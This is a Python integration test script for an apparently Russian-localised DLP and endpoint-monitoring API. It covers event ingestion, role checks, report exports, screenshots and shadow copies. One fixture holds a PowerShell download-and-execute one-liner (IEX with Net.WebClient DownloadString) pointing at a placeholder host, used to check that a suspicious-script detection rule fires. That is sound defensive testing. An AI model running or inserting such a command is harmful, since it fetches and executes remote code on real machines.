#!/usr/bin/env python3
"""Exercise the API on a newly installed, isolated synthetic instance."""
import argparse
import base64
import csv
import datetime as dt
import hashlib
import hmac
import io
import json
import mimetypes
import pathlib
import struct
import subprocess
import sys
import tempfile
import time
import urllib.parse
import uuid
import zipfile
import zlib


def expect(condition, message):
    if not condition:
        raise AssertionError(message)


def params(path, **values):
    return path + "?" + urllib.parse.urlencode(values)


def code(seed):
    key = base64.b32decode(seed + "=" * (-len(seed) % 8))
    digest = hmac.digest(key, (int(time.time()) // 30).to_bytes(8, "big"), "sha1")
    offset = digest[-1] & 15
    value = (int.from_bytes(digest[offset:offset + 4], "big") & 0x7FFFFFFF) % 1_000_000
    return f"{value:06d}"


def png():
    def chunk(name, body):
        return struct.pack(">I", len(body)) + name + body + struct.pack(">I", zlib.crc32(name + body))
    width, height = 320, 160
    pixels = (b"\x00" + b"\xff" * width) * height
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", width, height, 8, 0, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(pixels)) + chunk(b"IEND", b""))


class Api:
    def __init__(self, config, temporary):
        self.config = config
        self.temp = pathlib.Path(temporary)

    def call(self, method, path, *, status=200, data=None, actor=None, key=None, upload=None,
             binary=False, csrf=True, raw=None, headers=None):
        cfg = self.config
        command = ["curl", "--silent", "--show-error", "--max-time", "75", "--noproxy", "*",
                   "--request", method, "--write-out", "\n%{http_code}", "--cacert", cfg.ca]
        if cfg.connect_to:
            command += ["--connect-to", cfg.connect_to]
        if csrf:
            command += ["--header", "X-DLP-Request: 1"]
        if actor:
            jar = self.temp / (actor + ".cookies")
            command += ["--cookie", str(jar), "--cookie-jar", str(jar)]
        if key:
            command += ["--header", f"Authorization: Bearer {key}"]
        if data is not None:
            command += ["--header", "Content-Type: application/json", "--data-binary", "@-"]
        if raw is not None:
            command += ["--data-binary", "@-"]
        for header, value in (headers or {}).items():
            command += ["--header", f"{header}: {value}"]
        if upload:
            file, linked = upload
            media = mimetypes.guess_type(file)[0] or "application/octet-stream"
            command += ["--form", f"file=@{file};type={media}", "--form", f"eventId={linked}"]
        target = cfg.origin.rstrip("/") + (path if path == "/healthz" or path.startswith("/readonly") else "/api/v1" + path)
        command.append(target)
        request = json.dumps(data).encode() if data is not None else raw
        raw = subprocess.run(command, input=request, capture_output=True, check=True).stdout
        body, _, code_line = raw.rpartition(b"\n")
        expect(code_line == str(status).encode(),
               f"{method} {path}: HTTP {code_line!r}, expected {status}; response: {body!r}")
        if binary or not body:
            return body
        return json.loads(body)


def release_container(config):
    port = None
    if config.connect_to:
        parts = config.connect_to.split(":")
        if len(parts) >= 4:
            port = parts[3]
    if not port:
        port = urllib.parse.urlparse(config.origin).port
    expect(port, "catalog fixture needs the synthetic instance port")
    result = subprocess.run(["docker", "ps", "--filter", f"publish={port}", "--format", "{{.ID}}"],
                            capture_output=True, text=True)
    ids = [line.strip() for line in result.stdout.splitlines() if line.strip()]
    expect(len(ids) == 1,
           f"catalog fixture needs one docker web container on port {port}: {result.stderr.strip()}")
    return ids[0]


def install_release_catalog(config, directory, entries):
    stage = pathlib.Path(directory) / ("catalog-" + uuid.uuid4().hex)
    stage.mkdir()
    for entry, files in entries:
        for name, content in files.items():
            target = stage / name
            target.write_bytes(content)
            target.chmod(0o644)
    catalog = stage / "client-releases.json"
    catalog.write_text(json.dumps([entry for entry, _ in entries]))
    catalog.chmod(0o644)
    container = release_container(config)
    subprocess.run(["docker", "exec", container, "sh", "-euc",
                    "rm -f -- /var/lib/dlpsimple/releases/*"], check=True)
    subprocess.run(["docker", "cp", str(stage) + "/.",
                    f"{container}:/var/lib/dlpsimple/releases/"], check=True)


def verify_timeline(call, device_id, device_key, item, portal_event, now):
    invitation = call("POST", "/enrollment-tokens", actor="admin", data={"minutes": 5})["token"]
    unobserved = call("POST", "/enroll", data=dict(token=invitation, hostname="trial-unobserved", os="Windows test",
                                                 version="0.1.0"))["deviceId"]
    call("GET", "/devices", actor="analyst", status=403)
    call("GET", "/events/subjects?q=trial", actor="admin", status=403)
    call("GET", "/events/subjects?q=x", actor="analyst", status=400)
    call("GET", "/events/subjects?q=trial&from=2020-01-01&to=2025-01-01", actor="analyst", status=400)
    expect(call("GET", params("/events/subjects", q="%_"), actor="analyst") == {"devices": [], "accounts": []},
           "subject wildcard characters are literal")
    past = call("GET", params("/events/subjects", q="trial", to=(now - dt.timedelta(seconds=1)).isoformat()),
                actor="analyst")
    expect(not past["accounts"] and {row["deviceId"]: row["lastSeenAt"] for row in past["devices"]} ==
           {device_id: None, unobserved: None}, "registered devices stay reachable to diagnose absent coverage")
    subjects = call("GET", "/events/subjects?q=TRIAL", actor="analyst")
    expect([entry["deviceId"] for entry in subjects["devices"]] == [device_id, unobserved],
           "devices with observed events are listed first")
    expect(set(subjects["devices"][0]) == {"deviceId", "hostname", "sourceKind", "lastSeenAt"},
           "subject lookup excludes fleet management data")
    expect([entry["account"] for entry in subjects["accounts"]] == [item["account"]], "lookup includes observed accounts")

    windows_events = [
        dict(item, id=str(uuid.uuid4()), category="administration", source="windows-security",
             action="group-member-added", account="trial-profile-backup", context={"eventId": "4732"}),
        dict(item, id=str(uuid.uuid4()), category="powershell", source="windows-powershell",
             action="script-block-processed", account=item["account"].upper(), context={"eventId": "4104"}),
        dict(item, id=str(uuid.uuid4()), category="powershell", source="powershell-7",
             action="script-block-processed", context={"eventId": "4104"}),
    ]
    pushed = call("POST", "/device/events", key=device_key, data={"events": windows_events})
    expect(pushed["accepted"] == len(windows_events), "synthetic Windows event sources")
    deduplicated = call("GET", "/events/subjects?q=trial-profile", actor="analyst")["accounts"]
    expect(sorted(row["account"].lower() for row in deduplicated) == ["trial-profile", "trial-profile-backup"],
           "account lookup preserves distinct observed identities while folding case")
    bounded = [dict(item, id=str(uuid.uuid4()), account=f"bounded-fixture-{index:02}") for index in range(52)]
    expect(call("POST", "/device/events", key=device_key, data={"events": bounded})["accepted"] == len(bounded),
           "synthetic subject limit fixtures")
    expect(len(call("GET", "/events/subjects?q=bounded-fixture&limit=100", actor="analyst")["accounts"]) == 50,
           "account lookup upper bound")
    call("POST", "/policies", actor="owner", data=dict(enabled=True, categories=["browser", "powershell"],
        applications=[], group="timeline-collectors", description="Synthetic registered sources"))
    for kind, name, category, source, metadata in (
            ("browser", "Synthetic browser", "browser", "managed-browser", {"pageUrl": "https://support.example.test/synthetic"}),
            ("wef", "Synthetic WEF collector", "powershell", "windows-powershell", {"originHost": "original.example.test"})):
        registered = call("POST", "/sources", actor="owner", data={"name": name, "kind": kind})
        call("PATCH", "/devices/" + registered["deviceId"] + "/group", actor="owner", status=204,
             data={"group": "timeline-collectors"})
        observation = dict(item, id=str(uuid.uuid4()), category=category, source=source, account=None, context=metadata,
                           action="page-opened" if kind == "browser" else item["action"])
        accepted = call("POST", "/device/events", key=registered["deviceToken"], data={"events": [observation]})
        expect(accepted["accepted"] == 1, f"synthetic {kind} event accepted")
        filtered = call("GET", params("/events", origin=kind), actor="analyst")
        expect(len(filtered) == 1 and filtered[0]["id"] == observation["id"] and filtered[0]["origin"] == kind and
               filtered[0]["context"] == metadata, f"{kind} uses the registered origin and preserves allowed metadata")
        if kind == "wef":
            lookup = call("GET", "/events/subjects?q=Synthetic+WEF", actor="analyst")
            expect(len(lookup["devices"]) == 1 and lookup["devices"][0]["sourceKind"] == "wef" and
                   lookup["devices"][0]["hostname"] == name, "registered WEF source identified as a collector")

    matching = call("GET", params("/events", account=item["account"].upper()), actor="analyst")
    expect({row["id"] for row in matching} == {item["id"], portal_event["id"], *(e["id"] for e in windows_events[1:])},
           "exact case-insensitive account across sources")
    expect(all("materials" not in row for row in matching), "general timeline hides case material metadata")
    expect(call("GET", "/events?account=trial-prof", actor="analyst") == [], "partial account is only a lookup")
    security = call("GET", "/events?origin=windows-security", actor="analyst")
    expect([row["id"] for row in security] == [windows_events[0]["id"]], "Windows Security origin uses event source")
    powershell = params("/events", deviceId=device_id, category="powershell", origin="powershell", limit=1)
    first = call("GET", powershell, actor="analyst")
    second = call("GET", powershell + "&before=" + first[0]["id"], actor="analyst")
    expect([first[0]["id"], second[0]["id"]] == sorted(e["id"] for e in windows_events[1:]) and
           first[0]["occurredAt"] == second[0]["occurredAt"], "cursor sorts UUIDs at the same event time")
    expect(call("GET", powershell + "&before=" + second[0]["id"], actor="analyst") == [], "cursor exhaustion")
    call("GET", powershell + "&before=" + portal_event["id"], actor="analyst", status=404)
    call("GET", "/events?origin=invalid-origin", actor="analyst", status=400)
    call("GET", "/events?material=png", actor="analyst", status=400)
    call("GET", "/events/activity?material=png", actor="analyst", status=400)
    totals = call("GET", params("/events/activity", deviceId=device_id, origin="powershell", q="block-processed"),
                  actor="analyst")
    expect(len(totals) == 1 and totals[0]["category"] == "powershell" and totals[0]["count"] == 2,
           "activity uses the same device, origin and text search")


def verify_wef_identity(call, item, directory):
    collector = "wef-delivery"
    computer = "pc-wef01"
    case = call("POST", "/cases", actor="owner", status=201,
                data=dict(title="WEF report fixture", description="Event and delivery identities",
                          basis="Synthetic test", severity="low"))
    path = "/cases/" + case["id"]
    fixtures = (
        ("wef", collector, "powershell", "windows-powershell", [computer, None, "https://bad.example"]),
        ("browser", "browser-delivery", "browser", "wef-forwarded", ["forged-browser-host"]),
    )
    expected = {}
    for kind, delivery, category, source, hosts in fixtures:
        registered = call("POST", "/sources", actor="owner", data={"name": delivery, "kind": kind})
        device_id = registered["deviceId"]
        call("PATCH", "/devices/" + device_id + "/group", actor="owner", status=204,
             data={"group": "timeline-collectors"})
        # Browser fixtures carry a page URL; WEF fixtures carry the native originHost field.
        events = [dict(item, id=str(uuid.uuid4()), category=category, source=source, account=None,
                       action="page-opened" if kind == "browser" else item["action"],
                       context={} if hostname is None else
                       {"pageUrl": f"https://{hostname}/synthetic"} if kind == "browser" else {"originHost": hostname})
                  for hostname in hosts]
        ingested = call("POST", "/device/events", key=registered["deviceToken"], data={"events": events})
        expect(ingested["accepted"] == len(events), "WEF identity fixtures accepted")
        timeline = {row["id"]: row for row in call("GET", params("/events", deviceId=device_id), actor="analyst")}
        for event, hostname in zip(events, hosts):
            recorded = hostname if kind == "wef" and hostname == computer else None
            loaded = timeline[event["id"]]
            expect(loaded["hostname"] == delivery and loaded["deliveryHostname"] == delivery and
                   loaded["deviceId"] == device_id and loaded["eventHostname"] == recorded,
                   "only registered WEF provenance resolves a forwarded event hostname")
            expected[event["id"]] = (recorded, delivery)
            call("POST", path + "/events", actor="owner", status=204, data={"eventId": event["id"]})

    def check_csv(raw):
        rows = csv.DictReader(io.StringIO(raw.decode("utf-8-sig")))
        found = {row["Идентификатор"]: (row["Компьютер события"], row["Источник доставки"]) for row in rows}
        expect(found == {event: (hostname or "—", delivery) for event, (hostname, delivery) in expected.items()},
               "CSV separates the event computer from its delivery source")

    report = path + "/report?format="
    check_csv(call("GET", report + "csv", actor="owner", binary=True))
    html = call("GET", report + "html", actor="owner", binary=True).decode()
    expect(f"<td>{computer}" in html and f'<span class="secondary">{collector}</span>' in html and
           "forged-browser-host" not in html, "HTML reports carry verified event and delivery names")
    with zipfile.ZipFile(io.BytesIO(call("GET", report + "xlsx", actor="owner", binary=True))) as sheet:
        cells = sheet.read("xl/worksheets/events.xml").decode()
        expect(f"<t>{computer}</t>" in cells and f"<t>{collector}</t>" in cells and "forged-browser-host" not in cells,
               "spreadsheet reports carry verified event and delivery names")
    with zipfile.ZipFile(io.BytesIO(call("GET", report + "zip", actor="owner", binary=True))) as bundle:
        check_csv(bundle.read("events.csv"))
        json_events = json.loads(bundle.read("case.json"))["events"]
        expect({row["id"]: (row["eventHostname"], row["deliveryHostname"]) for row in json_events} == expected,
               "ZIP case metadata preserves both identities")
    pdf = pathlib.Path(directory) / "wef-identities.pdf"
    pdf.write_bytes(call("GET", report + "pdf", actor="owner", binary=True))
    text = call("POST", path + "/materials", actor="owner", status=201, upload=(pdf, ""))["ocrText"]
    expect(computer in text and collector in text and "forged-browser-host" not in text,
           "PDF reports render both identities readably")


def verify_windows_operations(call, device_id, key, item):
    actor = "S-1-5-21-1-2-3-1000"
    block, runspace = str(uuid.uuid4()), str(uuid.uuid4())
    powershell = dict(item, id=str(uuid.uuid4()), category="powershell", source="windows-powershell",
                      account=actor, session=None, action="script-invocation-ended", result="completed",
                      context={"eventId": "4106", "recordId": "17", "scriptBlockId": block, "runspaceId": runspace,
                               "reason": "SYNTHETIC_IGNORED_FIELD", "commandText": "SYNTHETIC_COMMAND"})
    membership = dict(item, id=str(uuid.uuid4()), category="administration", source="windows-security",
                      account=actor, session="0x1f", action="group-member-removed", result="success",
                      context={"eventId": "4733", "recordId": "23", "groupSid": "S-1-5-21-1-2-3-1001",
                               "memberSid": "S-1-5-21-1-2-3-1002", "actionId": "SYNTHETIC_IGNORED_FIELD"})
    target_context = {"eventId": "4724", "recordId": "27", "targetSid": "S-1-5-21-1-2-3-1003"}
    reset_failed = dict(membership, id=str(uuid.uuid4()), action="account-password-reset-attempted", result="failure",
                        context=dict(target_context, targetAccount="synthetic user", commandText="SYNTHETIC_COMMAND"))
    invalid_runspace = dict(powershell, id=str(uuid.uuid4()), context=dict(powershell["context"], runspaceId="synthetic text"))
    false_success = dict(powershell, id=str(uuid.uuid4()), result="success")
    invalid_sid = dict(membership, id=str(uuid.uuid4()), context=dict(membership["context"], memberSid="synthetic text"))
    invalid_target = dict(reset_failed, id=str(uuid.uuid4()), context=dict(target_context, targetSid="synthetic text"))
    unconfirmed_result = dict(reset_failed, id=str(uuid.uuid4()), result="observed")
    unsupported_failure = dict(reset_failed, id=str(uuid.uuid4()), action="account-deleted",
                               context=dict(target_context, eventId="4726"))
    wrong_source = dict(reset_failed, id=str(uuid.uuid4()), source="windows-powershell")
    wrong_category = dict(reset_failed, id=str(uuid.uuid4()), category="diagnostic")
    logon = dict(item, id=str(uuid.uuid4()), category="session", source="windows-security", session="0x1f", account=actor,
                 action="interactive-logon", result="success",
                 context={"eventId": "4624", "recordId": "30", "logonType": "10", "commandText": "SYNTHETIC_IGNORED"})
    network_logon = dict(logon, id=str(uuid.uuid4()), context=dict(logon["context"], logonType="3"))
    false_logon = dict(logon, id=str(uuid.uuid4()), action="interactive-logoff")
    unlock = dict(logon, id=str(uuid.uuid4()), action="workstation-unlocked",
                  context={"eventId": "4801", "recordId": "31", "wtsSessionId": "2"})
    invalid_wts = dict(unlock, id=str(uuid.uuid4()), context=dict(unlock["context"], wtsSessionId="rdp"))
    policy_change = dict(reset_failed, id=str(uuid.uuid4()), action="audit-policy-changed", result="success",
                         context={"eventId": "4719", "recordId": "32", "objectId": str(uuid.uuid4()),
                                  "auditChange": "success-added"})
    raw_policy = dict(policy_change, id=str(uuid.uuid4()), context=dict(policy_change["context"], auditChange="free text"))
    cmdlet_projection = {"eventId": "4103", "recordId": "38", "runspaceId": runspace, "commandName": "Set-LocalGroup"}
    cmdlet = dict(powershell, id=str(uuid.uuid4()), source="windows-powershell", action="administrative-cmdlet-observed",
                  result="observed", context=dict(cmdlet_projection, reason="private host command line"))
    other_cmdlet = dict(cmdlet, id=str(uuid.uuid4()), context=dict(cmdlet_projection, commandName="Write-Output"))
    false_cmdlet_success = dict(cmdlet, id=str(uuid.uuid4()), result="success")
    script = dict(powershell, id=str(uuid.uuid4()), action="script-block-processed", result="observed",
                  context={"eventId": "4104", "recordId": "39", "scriptBlockId": block,
                           "scriptText": "IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/a.ps1')"})
    response = call("POST", "/device/events", key=key,
                    data={"events": [powershell, membership, reset_failed, invalid_runspace, false_success, invalid_sid,
                                     invalid_target, unconfirmed_result, unsupported_failure, wrong_source, wrong_category,
                                     logon, network_logon, false_logon, unlock, invalid_wts, policy_change, raw_policy,
                                     cmdlet, other_cmdlet, false_cmdlet_success, script]})
    expect(response == {"accepted": 8, "discarded": 14, "duplicates": 0}, "typed Windows outcome and identifier validation")
    rows = call("GET", params("/events", deviceId=device_id, account=actor), actor="analyst")
    expect({row["id"]: row["context"] for row in rows} == {
        powershell["id"]: {"eventId": "4106", "recordId": "17", "scriptBlockId": block, "runspaceId": runspace},
        script["id"]: script["context"],
        cmdlet["id"]: cmdlet_projection,
        membership["id"]: {"eventId": "4733", "recordId": "23",
                           "groupSid": "S-1-5-21-1-2-3-1001", "memberSid": "S-1-5-21-1-2-3-1002"},
        reset_failed["id"]: target_context,
        logon["id"]: {"eventId": "4624", "recordId": "30", "logonType": "10"},
        unlock["id"]: unlock["context"],
        policy_change["id"]: policy_change["context"],
    }, "analyst timeline returns only the native event allowlist")
    script_incidents = call("GET", params("/incidents", eventId=script["id"]), actor="analyst")
    expect(any(incident["ruleId"] == "10000000-0000-4000-8000-000000000004" for incident in script_incidents),
           "suspicious PowerShell text triggers the built-in incident rule")


def verify_account_names(call, item):
    group = "Account names scope"
    policy = call("POST", "/policies", actor="owner", data=dict(enabled=True, categories=["application", "screen"],
        applications=["explorer.exe"], group=group, description="Synthetic account names"))
    sid = "S-1-5-21-1-2-3-2001"
    display = "CORP\\operator"
    stations = {}
    for hostname in ("accounts-a", "accounts-b"):
        token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": group})["token"]
        registered = call("POST", "/enroll", data=dict(token=token, hostname=hostname, os="Windows test",
                                                         version="0.16.1"))
        stations[hostname] = registered

    def event(hostname, event_id=None, action="foreground-entered", context=None):
        return dict(id=event_id or str(uuid.uuid4()), occurredAt=dt.datetime.now(dt.timezone.utc).isoformat(),
                    category="application", source="windows-session", account=sid, session="1", action=action,
                    result="observed", context=context or {"application": "explorer.exe"})

    first = stations["accounts-a"]
    before = event("accounts-a")
    call("POST", "/device/events", key=first["deviceToken"], data={"events": [before]})
    screenshot_id = uuid.uuid4()
    jpeg = (pathlib.Path(__file__).with_name("fixtures") / "tiny.jpg").read_bytes()
    call("POST", "/device/screenshots/" + str(screenshot_id), key=first["deviceToken"], status=204,
         headers={"Content-Type": "image/jpeg", "X-DLP-Account": sid}, raw=jpeg)
    call("POST", "/device/heartbeat", key=first["deviceToken"], status=400,
         data=dict(version="0.16.1", policyVersion=policy["version"], queueDepth=0, error="",
                   sourceStatus={}, accounts={"not-a-sid": display}))
    call("POST", "/device/heartbeat", key=first["deviceToken"], status=204,
         data=dict(version="0.16.1", policyVersion=policy["version"], queueDepth=0, error="",
                   sourceStatus={}, accounts={sid.lower(): display}))
    second = stations["accounts-b"]
    call("POST", "/device/heartbeat", key=second["deviceToken"], status=204,
         data=dict(version="0.16.1", policyVersion=policy["version"], queueDepth=0, error="",
                   sourceStatus={}, accounts={sid: display}))
    later = event("accounts-b")
    later_result = call("POST", "/device/events", key=second["deviceToken"], data={"events": [later]})
    expect(later_result["accepted"] == 1, f"second station account event accepted: {later_result}")
    call("POST", "/device/heartbeat", key=first["deviceToken"], status=204,
         data=dict(version="0.16.1", policyVersion=policy["version"], queueDepth=0, error="",
                   sourceStatus={}, accounts={sid: display}))

    loaded = call("GET", params("/events", deviceId=first["deviceId"]), actor="analyst")
    stored = next(row for row in loaded if row["id"] == before["id"])
    expect(stored["account"] == sid and stored["accountName"] == display,
           "heartbeat account map backfills previously stored events")
    expect(stored["actionLabel"] == "Активным приложением выбрано: Проводник (explorer.exe)" and
           stored["resultLabel"] == "Наблюдалось", "focus events are human-readable")
    listing = call("GET", "/fleet/devices/" + first["deviceId"] + "/screenshots?page=1&size=50", actor="owner")
    expect(next(row for row in listing["items"] if row["id"] == str(screenshot_id))["accountName"] == display,
           "heartbeat account map backfills screenshots")
    timeline = call("GET", "/fleet/devices/" + first["deviceId"] + "/screenshots/timeline?around=" + str(screenshot_id),
                    actor="owner")
    expect(timeline["truncated"] is False and any(row["id"] == str(screenshot_id) and row["accountName"] == display
           for row in timeline["items"]), "device screenshot timeline lists stored shot with account")
    expect([row["occurredAt"] for row in timeline["items"]] ==
           sorted(row["occurredAt"] for row in timeline["items"]), "device screenshot timeline is time ordered")
    fallback = call("GET", "/fleet/devices/" + first["deviceId"] + "/screenshots/timeline?around=" + str(uuid.uuid4()),
                    actor="owner")
    expect(fallback["truncated"] is False and any(row["id"] == str(screenshot_id) for row in fallback["items"]),
           "unknown around falls back to latest screenshots")
    latest = call("GET", "/fleet/devices/" + first["deviceId"] + "/screenshots/timeline", actor="owner")
    expect(latest["truncated"] is False and any(row["id"] == str(screenshot_id) for row in latest["items"]),
           "timeline without around returns latest screenshots")
    call("GET", "/fleet/devices/" + first["deviceId"] + "/screenshots/timeline", actor="analyst", status=403)
    call("GET", "/fleet/devices/" + str(uuid.uuid4()) + "/screenshots/timeline", actor="owner", status=404)

    subjects = call("GET", params("/events/subjects", q="operator"), actor="analyst")["accounts"]
    expect(len(subjects) == 1 and subjects[0]["accountName"] == display,
           "user lookup finds a username and folds computers with the same account identity")
    all_machines = call("GET", params("/events", accountName=display), actor="analyst")
    expect({row["id"] for row in all_machines} == {before["id"], later["id"], str(screenshot_id)} and
           {row["eventHostname"] for row in all_machines} == {"accounts-a", "accounts-b"} and
           all(row["accountName"] == display for row in all_machines),
           "accountName filter returns the user's events from every computer")
    related = call("GET", params("/events/related", accountName=display), actor="analyst")
    expect({row["hostname"]: row["events"] for row in related["devices"]} == {"accounts-a": 2, "accounts-b": 1},
           "user activity lists every computer for the selected username")
    counts = call("GET", params("/events/activity", accountName=display), actor="analyst")
    expect(sum(row["count"] for row in counts) == 3, "activity summary uses the same username slice")


def verify_forwarded_operations(call, item):
    registration = call("POST", "/sources", actor="owner", data={"name": "isolated-directory-forwarder", "kind": "wef"})
    source = registration["deviceId"]
    call("PATCH", "/devices/" + source + "/group", actor="owner", status=204, data={"group": "test-forwarded-typed"})
    call("POST", "/policies", actor="owner", data=dict(enabled=True, categories=["directory", "security"],
         applications=[], group="test-forwarded-typed", description="Scoped projected directory changes and USB disk recognition"))
    context = {"eventId": "5136", "recordId": "405", "originHost": "dc.example.test",
               "directoryAttribute": "userAccountControl", "objectId": str(uuid.uuid4()), "operationId": str(uuid.uuid4())}
    change = dict(item, id=str(uuid.uuid4()), category="directory", source="windows-event-forwarding",
                  account="S-1-5-21-1-2-3-1000", session="0xc7", action="directory-attribute-value-added",
                  result="success", context=dict(context, reason="SYNTHETIC_IGNORED"))
    unknown_attribute = dict(change, id=str(uuid.uuid4()), context=dict(context, directoryAttribute="unicodePwd"))
    disk = dict(item, id=str(uuid.uuid4()), category="security", source="windows-event-forwarding", account=None,
                session=None, action="usb-disk-recognized", result="success",
                context={"eventId": "6416", "recordId": "671", "originHost": "pc.example.test", "protocol": "usbstor"})
    assigned_user = dict(disk, id=str(uuid.uuid4()), account=change["account"])
    result = call("POST", "/device/events", key=registration["deviceToken"],
                  data={"events": [change, unknown_attribute, disk, assigned_user]})
    expect(result == {"accepted": 2, "discarded": 2, "duplicates": 0}, "typed forwarded audit filters")
    rows = {row["id"]: row for row in call("GET", params("/events", deviceId=source), actor="analyst")}
    expect(rows[change["id"]]["context"] == context and rows[change["id"]]["eventHostname"] == "dc.example.test" and
           rows[disk["id"]]["account"] is None and rows[disk["id"]]["eventHostname"] == "pc.example.test",
           "only approved directory projection and machine-level USB evidence are exposed")


def verify_windows_print(call, item):
    print_policy = dict(enabled=True, categories=["print"], applications=[], group="print-fixture",
                        description="Synthetic print scope")
    call("POST", "/policies", actor="owner", data=print_policy, status=400)
    policy = call("POST", "/policies", actor="owner", data=dict(print_policy, printers=[" Approved Queue ", "approved queue"]))
    expect(policy["printers"] == ["Approved Queue"], "printer allowlist is canonical and case-insensitive")
    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": "print-fixture"})["token"]
    station = call("POST", "/enroll", data=dict(token=token, hostname="trial-print", os="Windows test", version="0.6.0"))
    native = {"eventId": "307", "recordId": "12", "printJobId": "3", "printer": "Approved Queue", "pages": "2"}
    accepted = dict(item, id=str(uuid.uuid4()), category="print", source="windows-print", account="S-1-5-21-1-2-3-1000",
                    session=None, action="print-job-completed", result="reported", context=dict(native, documentTitle="synthetic title"))
    wrong_queue = dict(accepted, id=str(uuid.uuid4()), context=dict(native, printer="Other Queue"))
    wrong_source = dict(accepted, id=str(uuid.uuid4()), source="injected")
    wrong_result = dict(accepted, id=str(uuid.uuid4()), result="success")
    wrong_scope = dict(accepted, id=str(uuid.uuid4()), context=dict(native, pages="-2"))
    response = call("POST", "/device/events", key=station["deviceToken"],
                    data={"events": [accepted, wrong_queue, wrong_source, wrong_result, wrong_scope]})
    expect(response == {"accepted": 1, "discarded": 4, "duplicates": 0}, "print trust-boundary limits")
    displayed = call("GET", params("/events", subjectDeviceId=station["deviceId"], origin="windows-print"), actor="analyst")
    expect(len(displayed) == 1 and displayed[0]["id"] == accepted["id"] and displayed[0]["context"] == native,
           "only approved print metadata is displayed")


def verify_shadow_copies(call, item):
    group = "shadow-copy-fixture"
    base = dict(enabled=True, categories=["file", "print", "usb"], applications=["notepad.exe"],
                printers=["Approved Queue"], fileScopes=[r"corp|C:\Corporate\Docs"],
                description="Synthetic shadow copies", group=group, contact="")
    call("POST", "/policies", actor="owner", status=400,
         data=dict(base, categories=["print"], fileShadowCopyEnabled=True))
    call("POST", "/policies", actor="owner", status=400,
         data=dict(base, categories=["file"], printShadowEnabled=True))
    call("POST", "/policies", actor="owner", status=400,
         data=dict(base, fileShadowCopyEnabled=True, shadowMaxBytes=512))
    call("POST", "/policies", actor="owner", status=400,
         data=dict(base, fileShadowCopyEnabled=True, shadowMaxBytes=8388609))
    policy = call("POST", "/policies", actor="owner",
                  data=dict(base, fileShadowCopyEnabled=True, printShadowEnabled=True, shadowMaxBytes=2048))
    expect(policy["fileShadowCopyEnabled"] is True and policy["printShadowEnabled"] is True and
           policy["shadowMaxBytes"] == 2048, "shadow copy policy fields saved")
    presets = call("GET", "/policies/presets", actor="owner")
    dlp = next(row for row in presets if row["key"] == "dlp-standard")
    expect(dlp["fileShadowCopyEnabled"] is True and dlp["printShadowEnabled"] is False and
           dlp["shadowMaxBytes"] == 1048576, "policy preset carries shadow copy defaults")
    rules = call("GET", "/rules/presets", actor="owner")
    expect(any(row["key"] == "file-archive" and row["category"] == "file" and row["field"] == "fileName"
               for row in rules), "archive rule preset available")
    token = call("POST", "/enrollment-tokens", actor="owner", data={"minutes": 5, "group": group})["token"]
    device = call("POST", "/enroll", data={"token": token, "hostname": "shadow-copy-test",
                  "os": "Windows test", "version": "0.19.0"})
    key = device["deviceToken"]
    sid = "S-1-5-21-1-2-3-4001"
    content = b"synthetic shadow file contents\n"
    digest = hashlib.sha256(content).hexdigest()
    shadow_id = str(uuid.uuid4())
    shadow_fields = {"shadowId": shadow_id, "sha256": digest, "fileName": "example.txt",
                     "fileSize": str(len(content)), "mediaType": "text/plain", "shadowTruncated": "false"}
    file_event = dict(item, id=str(uuid.uuid4()), category="file", source="windows-file-ops", account=sid,
                      session="2", action="file-created", result="observed",
                      context={"scopeId": "corp", "relativePath": r"Reports\example.txt",
                               "policyVersion": str(policy["version"]), "application": "notepad.exe",
                               "initiatorPid": "4242", "initiatorApplication": "explorer.exe",
                               "initiatorSource": "etw", **shadow_fields})
    rename = dict(item, id=str(uuid.uuid4()), category="file", source="windows-file-ops", account=sid,
                  session="2", action="file-renamed", result="observed",
                  context={"scopeId": "corp", "relativePath": r"Reports\renamed.txt",
                           "previousPath": r"Reports\example.txt", "policyVersion": str(policy["version"])})
    usb_mount = dict(item, id=str(uuid.uuid4()), category="usb", source="windows-usb-device", account=sid,
                     session="2", action="usb-volume-mounted", result="observed",
                     context={"mountPoint": "E:\\", "volumeLabel": "SYNTHETIC", "fileSystem": "FAT32",
                              "volumeSerial": "1A2B3C4D"})
    print_content = b"%!PS-Adobe-3.0 synthetic spool\n"
    print_shadow = str(uuid.uuid4())
    print_fields = {"shadowId": print_shadow, "sha256": hashlib.sha256(print_content).hexdigest(),
                    "fileName": "00042.SPL", "fileSize": str(len(print_content)),
                    "mediaType": "application/octet-stream", "shadowTruncated": "false"}
    print_event = dict(item, id=str(uuid.uuid4()), category="print", source="windows-print-spool", account=sid,
                       session="2", action="print-shadow-captured", result="observed",
                       context=dict(print_fields, initiatorSource="print-owner"))
    invalid = [
        dict(file_event, id=str(uuid.uuid4()), context=dict(file_event["context"], scopeId="other")),
        dict(file_event, id=str(uuid.uuid4()), context=dict(file_event["context"], policyVersion=str(policy["version"] - 1))),
        dict(file_event, id=str(uuid.uuid4()), context=dict(file_event["context"], relativePath=r"..\escape.txt")),
        dict(file_event, id=str(uuid.uuid4()), context=dict(file_event["context"], sha256="z" * 64)),
        dict(file_event, id=str(uuid.uuid4()), context={k: v for k, v in file_event["context"].items() if k != "sha256"}),
        dict(rename, id=str(uuid.uuid4()), context=dict(rename["context"], previousPath=r"C:\Corporate\Docs\x.txt")),
        dict(usb_mount, id=str(uuid.uuid4()), context={"mountPoint": "C:\\Windows\\"}),
        dict(usb_mount, id=str(uuid.uuid4()), source="windows-usb-audit"),
        dict(print_event, id=str(uuid.uuid4()), context={k: v for k, v in print_fields.items() if k != "shadowId"}),
        dict(print_event, id=str(uuid.uuid4()), source="windows-print", action="print-job-completed", result="reported"),
        dict(file_event, id=str(uuid.uuid4()), context=dict(file_event["context"], initiatorSource="unknown")),
        dict(file_event, id=str(uuid.uuid4()), context={k: v for k, v in file_event["context"].items() if k != "initiatorPid"}),
        dict(file_event, id=str(uuid.uuid4()), context=dict(file_event["context"], initiatorSource="active-user-fallback")),
        dict(print_event, id=str(uuid.uuid4()), context=dict(print_event["context"], initiatorPid="99")),
    ]
    response = call("POST", "/device/events", key=key,
                    data={"events": [file_event, rename, usb_mount, print_event] + invalid})
    expect(response == {"accepted": 4, "discarded": len(invalid), "duplicates": 0},
           f"typed file operation, removable media and spool contract: {response}")
